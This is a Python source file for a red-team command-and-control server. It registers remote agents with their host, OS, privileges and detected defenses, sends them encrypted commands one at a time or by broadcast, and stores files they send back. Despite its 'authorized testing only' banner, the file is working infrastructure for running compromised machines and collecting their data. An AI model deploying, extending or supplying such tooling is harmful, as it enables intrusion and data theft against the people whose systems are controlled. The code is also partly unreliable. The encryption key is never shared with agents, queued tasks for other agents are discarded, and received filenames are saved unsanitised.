#!/usr/bin/env python3
"""
Advanced C2 Server - Real Command & Control
FOR AUTHORIZED TESTING ONLY
"""

import asyncio
import ssl
import json
import sqlite3
import os
import base64
from datetime import datetime
from cryptography.fernet import Fernet

class AdvancedC2:
    def __init__(self, host='0.0.0.0', port=8443):
        self.host = host
        self.port = port
        self.agents = {}
        self.command_queue = asyncio.Queue()
        self.encryption_key = Fernet.generate_key()
        self.fernet = Fernet(self.encryption_key)
        
        # Database for agent management
        self.setup_database()
    
    def setup_database(self):
        """Setup SQLite database for agent tracking"""
        self.conn = sqlite3.connect('c2_database.db', check_same_thread=False)
        cursor = self.conn.cursor()
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS agents (
                id TEXT PRIMARY KEY,
                hostname TEXT,
                os TEXT,
                first_seen TEXT,
                last_seen TEXT,
                privileges INTEGER,
                status TEXT
            )
        ''')
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                agent_id TEXT,
                command TEXT,
                timestamp TEXT,
                result TEXT
            )
        ''')
        
        self.conn.commit()
    
    async def handle_agent(self, reader, writer):
        """Handle advanced agent connections"""
        agent_addr = writer.get_extra_info('peername')
        
        try:
            # Receive encrypted handshake
            encrypted_data = await reader.read(1024)
            handshake = self.fernet.decrypt(encrypted_data).decode()
            agent_info = json.loads(handshake)
            
            agent_id = agent_info['agent_id']
            
            # Register agent
            self.agents[agent_id] = {
                'writer': writer,
                'reader': reader,
                'info': agent_info,
                'first_seen': datetime.now(),
                'last_seen': datetime.now(),
                'active': True
            }
            
            # Update database
            self.update_agent_database(agent_id, agent_info)
            
            print(f"[+] Advanced agent connected: {agent_id}")
            print(f"    Host: {agent_info.get('hostname', 'Unknown')}")
            print(f"    OS: {agent_info.get('os', 'Unknown')}")
            print(f"    Privileges: {agent_info.get('privileges', 'Unknown')}")
            
            if agent_info.get('defenses'):
                print(f"    Defenses: {', '.join(agent_info['defenses'])}")
            
            # Main command loop
            await self.advanced_command_loop(agent_id, reader, writer)
            
        except Exception as e:
            print(f"[-] Agent handling error: {e}")
        finally:
            await self.cleanup_agent(agent_id)
    
    def update_agent_database(self, agent_id, agent_info):
        """Update agent information in database"""
        cursor = self.conn.cursor()
        
        cursor.execute('''
            INSERT OR REPLACE INTO agents 
            (id, hostname, os, first_seen, last_seen, privileges, status)
            VALUES (?, ?, ?, ?, ?, ?, ?)
        ''', (
            agent_id,
            agent_info.get('hostname', 'Unknown'),
            agent_info.get('os', 'Unknown'),
            datetime.now().isoformat(),
            datetime.now().isoformat(),
            1 if agent_info.get('privileges', False) else 0,
            'Active'
        ))
        
        self.conn.commit()
    
    async def advanced_command_loop(self, agent_id, reader, writer):
        """Advanced command processing with file transfer support"""
        while True:
            try:
                # Check for queued commands
                if not self.command_queue.empty():
                    task = await self.command_queue.get()
                    if task['agent_id'] == agent_id:
                        await self.send_encrypted_command(agent_id, task['command'])
                
                # Listen for agent responses
                data = await asyncio.wait_for(reader.read(8192), timeout=60.0)
                if data:
                    await self.handle_agent_response(agent_id, data)
                
                # Update last seen
                self.agents[agent_id]['last_seen'] = datetime.now()
                self.update_last_seen(agent_id)
                
            except asyncio.TimeoutError:
                continue
            except Exception as e:
                print(f"[-] Command loop error for {agent_id}: {e}")
                break
    
    async def send_encrypted_command(self, agent_id, command):
        """Send encrypted command to agent"""
        if agent_id in self.agents and self.agents[agent_id]['active']:
            writer = self.agents[agent_id]['writer']
            
            # Encrypt command
            encrypted_command = self.fernet.encrypt(json.dumps(command).encode())
            
            writer.write(encrypted_command)
            await writer.drain()
            
            print(f"[+] Sent encrypted command to {agent_id}: {command}")
            
            # Log command in database
            self.log_command(agent_id, command)
    
    async def handle_agent_response(self, agent_id, data):
        """Process agent responses including file data"""
        try:
            # Decrypt response
            decrypted_data = self.fernet.decrypt(data).decode()
            response = json.loads(decrypted_data)
            
            print(f"[+] Received from {agent_id}: {response.get('success', False)}")
            
            # Handle file downloads
            if 'file_data' in response:
                self.save_downloaded_file(response)
            
            # Log result in database
            self.log_command_result(agent_id, response)
            
        except Exception as e:
            print(f"[-] Error processing response: {e}")
    
    def save_downloaded_file(self, response):
        """Save downloaded file from agent"""
        try:
            file_data = base64.b64decode(response['file_data'])
            filename = response.get('file_name', 'downloaded_file')
            
            with open(f"downloads/{filename}", 'wb') as f:
                f.write(file_data)
            
            print(f"[+] File downloaded: downloads/{filename}")
        except Exception as e:
            print(f"[-] File save error: {e}")
    
    def log_command(self, agent_id, command):
        """Log command to database"""
        cursor = self.conn.cursor()
        cursor.execute(
            'INSERT INTO commands (agent_id, command, timestamp) VALUES (?, ?, ?)',
            (agent_id, json.dumps(command), datetime.now().isoformat())
        )
        self.conn.commit()
    
    def log_command_result(self, agent_id, result):
        """Log command result to database"""
        cursor = self.conn.cursor()
        cursor.execute(
            'UPDATE commands SET result = ? WHERE agent_id = ? AND timestamp = (SELECT MAX(timestamp) FROM commands WHERE agent_id = ?)',
            (json.dumps(result), agent_id, agent_id)
        )
        self.conn.commit()
    
    def update_last_seen(self, agent_id):
        """Update agent last seen timestamp"""
        cursor = self.conn.cursor()
        cursor.execute(
            'UPDATE agents SET last_seen = ? WHERE id = ?',
            (datetime.now().isoformat(), agent_id)
        )
        self.conn.commit()
    
    async def task_agent(self, agent_id, command):
        """Queue task for specific agent"""
        task = {
            'agent_id': agent_id,
            'command': command,
            'timestamp': datetime.now().isoformat()
        }
        await self.command_queue.put(task)
    
    async def broadcast_command(self, command):
        """Send command to all active agents"""
        for agent_id in self.agents:
            if self.agents[agent_id]['active']:
                await self.task_agent(agent_id, command)
    
    async def cleanup_agent(self, agent_id):
        """Clean up agent resources"""
        if agent_id in self.agents:
            self.agents[agent_id]['active'] = False
            
            # Update database status
            cursor = self.conn.cursor()
            cursor.execute(
                'UPDATE agents SET status = ? WHERE id = ?',
                ('Offline', agent_id)
            )
            self.conn.commit()
            
            try:
                writer = self.agents[agent_id]['writer']
                writer.close()
                await writer.wait_closed()
            except:
                pass
            
            print(f"[-] Agent {agent_id} disconnected")
    
    async def start_server(self):
        """Start advanced C2 server"""
        # Create SSL context with proper certificates
        ssl_context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE
        ssl_context.load_cert_chain('server.crt', 'server.key')
        
        # Create downloads directory
        os.makedirs('downloads', exist_ok=True)
        
        server = await asyncio.start_server(
            self.handle_agent,
            self.host,
            self.port,
            ssl=ssl_context
        )
        
        print(f"[+] Advanced C2 Server listening on {self.host}:{self.port}")
        print("[+] Features: Encryption, Database, File Transfer, Agent Management")
        print("[+] Ready for authorized operations...")
        
        async with server:
            await server.serve_forever()
    
    def get_agent_stats(self):
        """Get statistics about connected agents"""
        cursor = self.conn.cursor()
        
        cursor.execute('SELECT COUNT(*) FROM agents WHERE status = "Active"')
        active_count = cursor.fetchone()[0]
        
        cursor.execute('SELECT COUNT(*) FROM agents')
        total_count = cursor.fetchone()[0]
        
        return {
            'active_agents': active_count,
            'total_agents': total_count,
            'online_agents': len([a for a in self.agents.values() if a['active']])
        }

async def main():
    print("íº€ ADVANCED RED TEAM C2 SERVER")
    print("=" * 50)
    print("FOR AUTHORIZED SECURITY TESTING ONLY")
    print("=" * 50)
    
    c2 = AdvancedC2()
    
    # Display stats
    stats = c2.get_agent_stats()
    print(f"í³Š Database: {stats['total_agents']} total agents, {stats['active_agents']} active")
    
    try:
        await c2.start_server()
    except KeyboardInterrupt:
        print("\n[!] Server stopped by user")
    except Exception as e:
        print(f"[-] Server error: {e}")

if __name__ == "__main__":
    asyncio.run(main())
